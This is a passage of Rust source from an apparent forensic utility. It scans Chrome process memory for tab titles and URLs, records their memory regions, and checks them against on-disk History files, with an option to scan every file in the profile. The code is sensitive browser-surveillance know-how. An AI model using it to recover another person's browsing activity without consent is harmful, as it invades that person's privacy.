    if u.len() < URL_MIN_LEN || URL_NOISE.iter().any(|n| low.contains(n)) {
        return None;
    }
    if low.starts_with("https://support.google.com/") && low.contains("?p=") {
        return None;
    }
    if low.starts_with("https://www.google.") && low.contains("/search?") && !has_nonempty_q(&low) {
        return None;
    }
    if has_glued_url(&low) {
        return None;
    }
    if u.contains("%s")
        || u.contains('*')
        || low.ends_with("_default")
        || low.rsplit('/').next().unwrap_or("").contains("_default")
    {
        return None;
    }
    let (_, rest) = u.split_once("://")?;
    let host_port_len = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let host_port = &rest[..host_port_len];
    let host_port = host_port.rsplit('@').next().unwrap_or(host_port);
    let (host, port) = match host_port.split_once(':') {
        Some((h, p)) => (h, Some(p)),
        None => (host_port, None),
    };
    if let Some(p) = port {
        if p.is_empty() || !p.bytes().all(|b| b.is_ascii_digit()) {
            return None;
        }
    }
    let labels: Vec<&str> = host.split('.').collect();
    if labels.len() < 2 || host != host.to_ascii_lowercase() || labels.iter().any(|l| l.is_empty())
    {
        return None;
    }
    if !valid_tld(labels[labels.len() - 1]) {
        return None;
    }
    let path = &rest[host_port_len..];
    if path.is_empty() {
        return None;
    }
    let path_only = path.split(['?', '#']).next().unwrap_or(path);
    if path_only.len() == 2 {
        return None;
    }
    if is_resource_path(&path_only.to_ascii_lowercase()) {
        return None;
    }
    Some(u)
}

fn url_core(u: &str) -> Option<(Vec<u8>, Vec<u8>)> {
    let (_, rest) = u.split_once("://")?;
    let host_port_len = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let host_port = &rest[..host_port_len];
    let host_port = host_port.rsplit('@').next().unwrap_or(host_port);
    let host = host_port
        .split(':')
        .next()
        .unwrap_or(host_port)
        .to_ascii_lowercase();
    let host = host.strip_prefix("www.").unwrap_or(&host).to_string();
    let after_host = &rest[host_port_len..];
    let no_frag = after_host.split('#').next().unwrap_or(after_host);
    let (path, query) = match no_frag.split_once('?') {
        Some((p, q)) => (p, q),
        None => (no_frag, ""),
    };
    let qval = if query.is_empty() {
        None
    } else {
        query
            .split('&')
            .find_map(|kv| kv.strip_prefix("q="))
            .filter(|v| !v.is_empty())
    };
    let needle = if let Some(qv) = qval {
        if path == "/" || path == "/search" || path.ends_with("/search") {
            format!("{}{}?q={}", host, path, qv)
        } else {
            format!("{}{}", host, path)
        }
    } else if path == "/" && !query.is_empty() {
        let first = query.split('&').next().unwrap_or("");
        format!("{}/?{}", host, first)
    } else {
        format!("{}{}", host, path)
    };
    if needle.len() < MIN_TITLE_CORE {
        return None;
    }
    let wide: Vec<u8> = needle
        .encode_utf16()
        .flat_map(|x| x.to_le_bytes())
        .collect();
    Some((needle.into_bytes(), wide))
}

fn find_bytes(hay: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || hay.len() < needle.len() {
        return None;
    }
    let first = needle[0];
    let mut offset = 0usize;
    while offset + needle.len() <= hay.len() {
        let p = hay[offset..hay.len() - needle.len() + 1]
            .iter()
            .position(|&b| b == first)?;
        let idx = offset + p;
        if &hay[idx..idx + needle.len()] == needle {
            return Some(idx);
        }
        offset = idx + 1;
    }
    None
}

fn is_ascii_print(b: u8) -> bool {
    (0x20..0x7F).contains(&b)
}

fn clean_title(raw: &str) -> Option<String> {
    let mut t = raw.trim().to_string();
    if t.chars().count() < 2 {
        return None;
    }

    // Chrome groups tab titles as "<title> and N more page(s)".
    t = strip_more_pages(&t).to_string();

    // Chrome stores some titles after a stray '@' byte.
    if let Some(rest) = t.strip_prefix('@') {
        if !rest.is_empty() && !rest.starts_with(char::is_whitespace) {
            t = rest.to_string();
        }
    }

    t = t.trim().to_string();
    if t.chars().count() < 2 {
        return None;
    }
    if !t.chars().any(|c| c.is_alphanumeric() || (c as u32) >= 0x80) {
        return None;
    }

    let low = t.to_lowercase();
    if low.starts_with("group |") {
        return None;
    }
    if low.contains("window split layout") || low.contains("window focus layout") {
        return None;
    }
    // Windows Snap accessibility labels: "<title>, Bottom right quarter, 50% width..."
    if low.contains("% width") {
        return None;
    }
    if low.contains(", ") {
        let dir = [" top", " bottom", " left", " right"]
            .iter()
            .any(|k| low.contains(k));
        let frac = [" quarter", " half", " third", " two-thirds"]
            .iter()
            .any(|k| low.contains(k));
        if dir && frac {
            return None;
        }
    }
    // Chrome's own pages and fragments that are tails of them ("s new").
    for page in CHROME_PAGES {
        if let Some(prefix) = page.strip_suffix(low.as_str()) {
            if prefix.is_empty() || !prefix.ends_with(' ') {
                return None;
            }
        }
    }
    Some(t)
}

fn strip_more_pages(t: &str) -> &str {
    for suffix in [" more pages", " more page"] {
        if let Some(body) = t.strip_suffix(suffix) {
            let digits_start = body
                .rfind(|c: char| !c.is_ascii_digit())
                .map(|i| i + 1)
                .unwrap_or(0);
            if digits_start < body.len()
                && digits_start >= 5
                && body[..digits_start].ends_with(" and ")
            {
                return &body[..digits_start - 5];
            }
        }
    }
    t
}

fn default_user_data_dir() -> Option<PathBuf> {
    env::var_os("LOCALAPPDATA").map(|p| {
        PathBuf::from(p)
            .join("Google")
            .join("Chrome")
            .join("User Data")
    })
}

/// First up to 60 character alphanumeric core of a title as (UTF-8, UTF-16LE)
/// needles, skipping leading non alphanumeric characters.
fn title_core(t: &str) -> Option<(Vec<u8>, Vec<u8>)> {
    let core: String = t
        .chars()
        .skip_while(|c| !c.is_alphanumeric())
        .take(MAX_TITLE_CORE_CHARS)
        .collect();
    if core.chars().count() < MIN_TITLE_CORE {
        return None;
    }
    let wide: Vec<u8> = core.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
    Some((core.into_bytes(), wide))
}

struct DiskIndex {
    files: usize,
    bytes: u64,
    /// Titles whose core was found in at least one file of the profile.
    matched: HashSet<String>,
}

impl DiskIndex {
    fn build(
        root: &Path,
        queries: &[(String, Vec<u8>, Vec<u8>)],
        all_files: bool,
    ) -> Result<DiskIndex, String> {
        if !root.is_dir() {
            return Err(format!("profile path not found: {}", root.display()));
        }
        // Profile dirs: root itself and/or direct children that hold a History DB.
        let mut profile_dirs: Vec<PathBuf> = Vec::new();
        if root.join("History").is_file() {
            profile_dirs.push(root.to_path_buf());
        }
        if let Ok(rd) = std::fs::read_dir(root) {
            let mut kids: Vec<PathBuf> = rd
                .flatten()
                .map(|e| e.path())
                .filter(|p| p.is_dir() && p.join("History").is_file())
                .collect();
            kids.sort();
            profile_dirs.extend(kids);
        }
        if profile_dirs.is_empty() {
            return Err(format!(
                "no Chrome profile (History database) under {}",
                root.display()
            ));
        }

        // Quiet default: History database files only (no Cookies / Login Data reads).
        let mut files_to_scan: Vec<PathBuf> = Vec::new();
        if all_files {
            let mut stack: Vec<PathBuf> = profile_dirs.clone();
            while let Some(dir) = stack.pop() {
                if let Ok(rd) = std::fs::read_dir(&dir) {
                    for e in rd.flatten() {
                        let p = e.path();
                        if let Ok(md) = std::fs::metadata(&p) {
                            if md.is_dir() {
                                if !md.file_type().is_symlink() {
                                    stack.push(p);
                                }
                            } else if md.is_file() {
                                files_to_scan.push(p);
                            }
                        }
                    }
                }
            }
            files_to_scan.sort();
        } else {
            for d in &profile_dirs {
                for name in ["History", "History-journal", "History-wal"] {
                    let p = d.join(name);
                    if p.is_file() {
                        files_to_scan.push(p);
                    }
                }
            }
        }

        struct Needle {
            key: String,
            ascii: Vec<u8>,
            wide: Vec<u8>,
        }
        let mut needles: Vec<Needle> = Vec::new();
        for (key, ascii, wide) in queries {
            needles.push(Needle {
                key: key.clone(),
                ascii: ascii.clone(),
                wide: wide.clone(),
            });
        }

        if needles.is_empty() {
            // No memory titles to classify: do not touch the profile at all.
            return Ok(DiskIndex {
                files: 0,
                bytes: 0,
                matched: HashSet::new(),
            });
        }

        let mut matched: HashSet<String> = HashSet::new();
        let mut files = 0usize;
        let mut bytes = 0u64;
        for p in files_to_scan {
            let md = match std::fs::metadata(&p) {
                Ok(m) => m,
                Err(_) => continue,
            };
            if md.len() == 0 || md.len() > MAX_DISK_FILE {
                continue;
            }
            let data = match std::fs::read(&p) {
                Ok(d) => d,
                Err(_) => continue,
            };
            files += 1;
            bytes += data.len() as u64;
            for n in &needles {
                if matched.contains(&n.key) {
                    continue;
                }
                if find_bytes(&data, &n.ascii).is_some() || find_bytes(&data, &n.wide).is_some() {
                    matched.insert(n.key.clone());
                }
            }
            if !needles.is_empty() && matched.len() == needles.len() {
                break;
            }
        }
        Ok(DiskIndex {
            files,
            bytes,
            matched,
        })
    }
}

fn protect_name(p: u32) -> String {
    match p {
        0x02 => "R".into(),
        0x04 => "RW".into(),
        0x08 => "WC".into(),
        0x20 => "XR".into(),
        0x40 => "XRW".into(),
        0x80 => "XWC".into(),
        x => format!("0x{x:X}"),
    }
}

fn type_name(t: u32) -> String {
    match t {
        0x20000 => "PRIVATE".into(),
        0x40000 => "MAPPED".into(),
        0x1000000 => "IMAGE".into(),
        x => format!("0x{x:X}"),
    }
}

fn region_label(protect: u32, ty: u32) -> String {
    format!("{} {}", type_name(ty), protect_name(protect))
}

const MAX_TEXT_DISPLAY: usize = 100;

struct BoxRow {
    class: &'static str,
    copies: u32,
    utf16le: u32,
    ascii: u32,
    addr: String,
    region: String,
    text: String,
}

fn truncate_text(s: &str) -> String {
    if s.chars().count() <= MAX_TEXT_DISPLAY {
        s.to_string()
    } else {
        let mut cut: String = s.chars().take(MAX_TEXT_DISPLAY - 2).collect();
        cut.push_str("..");
        cut
    }
}

fn print_reports(reports: &[ProcessReport]) {
    let mut rows: Vec<BoxRow> = Vec::new();
    for r in reports {
        if !r.ok {
            eprintln!(
                "{} (pid {}): {}",
                r.process,
                r.pid,
                r.error.as_deref().unwrap_or("open failed")
            );
            continue;
        }
        for t in &r.titles {
            rows.push(BoxRow {
                class: t.class.label(),
                copies: t.utf16le + t.ascii,
                utf16le: t.utf16le,
                ascii: t.ascii,
                addr: format!("0x{:X}", t.first_addr),
                region: region_label(t.first_protect, t.first_type),
                text: truncate_text(&t.title),
            });
        }
        for u in &r.urls {
            rows.push(BoxRow {
                class: u.class.label(),
                copies: u.utf16le + u.ascii,
                utf16le: u.utf16le,
                ascii: u.ascii,
                addr: format!("0x{:X}", u.first_addr),
                region: region_label(u.first_protect, u.first_type),
                text: truncate_text(&u.url),
            });
        }
    }
    if rows.is_empty() {
        return;
    }

    let headers = [
        "class", "copies", "utf16le", "ascii", "addr", "region", "text",
    ];
    let mut w = [0usize; 7];
    for (i, h) in headers.iter().enumerate() {
        w[i] = h.chars().count();
    }
    for r in &rows {
        w[0] = w[0].max(r.class.chars().count());
        w[1] = w[1].max(r.copies.to_string().len());
        w[2] = w[2].max(r.utf16le.to_string().len());
        w[3] = w[3].max(r.ascii.to_string().len());
        w[4] = w[4].max(r.addr.chars().count());
        w[5] = w[5].max(r.region.chars().count());
        w[6] = w[6].max(r.text.chars().count());
    }

    let border = |left: &str, mid: &str, right: &str| {
        let mut s = String::from(left);
        for (i, width) in w.iter().enumerate() {
            if i > 0 {
                s.push_str(mid);
            }
            for _ in 0..(width + 2) {
                s.push('─');
            }
        }
        s.push_str(right);
        s
    };

    println!("{}", border("┌", "┬", "┐"));
    println!(
        "│ {:<w0$} │ {:>w1$} │ {:>w2$} │ {:>w3$} │ {:<w4$} │ {:<w5$} │ {:<w6$} │",
        headers[0],
        headers[1],
        headers[2],
        headers[3],
        headers[4],
        headers[5],
        headers[6],
        w0 = w[0],
        w1 = w[1],
        w2 = w[2],
        w3 = w[3],
        w4 = w[4],
        w5 = w[5],
        w6 = w[6]
    );
    println!("{}", border("├", "┼", "┤"));
    for r in &rows {
        println!(
            "│ {:<w0$} │ {:>w1$} │ {:>w2$} │ {:>w3$} │ {:<w4$} │ {:<w5$} │ {:<w6$} │",
            r.class,
            r.copies,
            r.utf16le,
            r.ascii,
            r.addr,
            r.region,
            r.text,
            w0 = w[0],
            w1 = w[1],
            w2 = w[2],
            w3 = w[3],
            w4 = w[4],
            w5 = w[5],
            w6 = w[6]
        );
    }
    println!("{}", border("└", "┴", "┘"));
}

fn json_escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('"');
    for c in s.chars() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if (c as u32) < 0x20 => out.push_str(&format!("\\u{:04x}", c as u32)),
            c => out.push(c),
        }
    }
    out.push('"');
    out
}

fn reports_to_json(reports: &[&ProcessReport]) -> String {
    let mut s = String::from("[\n");
    for (ri, r) in reports.iter().enumerate() {
        s.push_str("  {\n");
        s.push_str(&format!("    \"process\": {},\n", json_escape(&r.process)));
        s.push_str(&format!("    \"pid\": {},\n", r.pid));
        s.push_str(&format!("    \"ok\": {},\n", r.ok));
        match &r.error {
            Some(e) => s.push_str(&format!("    \"error\": {},\n", json_escape(e))),
            None => s.push_str("    \"error\": null,\n"),
        }
        s.push_str(&format!("    \"bytes_read\": {},\n", r.bytes_read));
        s.push_str(&format!("    \"regions_read\": {},\n", r.regions_read));
        s.push_str(&format!("    \"queries\": {},\n", r.queries));
        s.push_str(&format!("    \"reads\": {},\n", r.reads));
        s.push_str(&format!("    \"elapsed_ms\": {},\n", r.elapsed_ms));
        match &r.profile {
            Some(p) => s.push_str(&format!("    \"profile\": {},\n", json_escape(p))),
            None => s.push_str("    \"profile\": null,\n"),
        }
        s.push_str(&format!("    \"disk_files\": {},\n", r.disk_files));
        s.push_str(&format!("    \"disk_bytes\": {},\n", r.disk_bytes));
        s.push_str("    \"titles\": [");
        for (ti, t) in r.titles.iter().enumerate() {
            if ti > 0 {
                s.push(',');
            }
            s.push_str("\n      {\"title\": ");
            s.push_str(&json_escape(&t.title));
            s.push_str(&format!(
                ", \"class\": \"{}\", \"copies\": {}, \"utf16le\": {}, \"ascii\": {}, \"first_address\": \"0x{:X}\", \"first_region\": {}}}",
                t.class.label(),
                t.utf16le + t.ascii,
                t.utf16le,
                t.ascii,
                t.first_addr,
                json_escape(&region_label(t.first_protect, t.first_type))
            ));
        }
        if !r.titles.is_empty() {
            s.push_str("\n    ");
        }
        s.push_str("],\n    \"urls\": [");
        for (ui, u) in r.urls.iter().enumerate() {
            if ui > 0 {
                s.push(',');
            }
            s.push_str("\n      {\"url\": ");
            s.push_str(&json_escape(&u.url));
            s.push_str(&format!(
                ", \"class\": \"{}\", \"copies\": {}, \"utf16le\": {}, \"ascii\": {}, \"first_address\": \"0x{:X}\", \"first_region\": {}}}",
                u.class.label(),
                u.utf16le + u.ascii,
                u.utf16le,
                u.ascii,
                u.first_addr,
                json_escape(&region_label(u.first_protect, u.first_type))
            ));
        }
        if !r.urls.is_empty() {
            s.push_str("\n    ");
        }
        s.push_str("]\n  }");
        if ri + 1 < reports.len() {
            s.push(',');
        }
        s.push('\n');
    }
    s.push(']');
    s
}
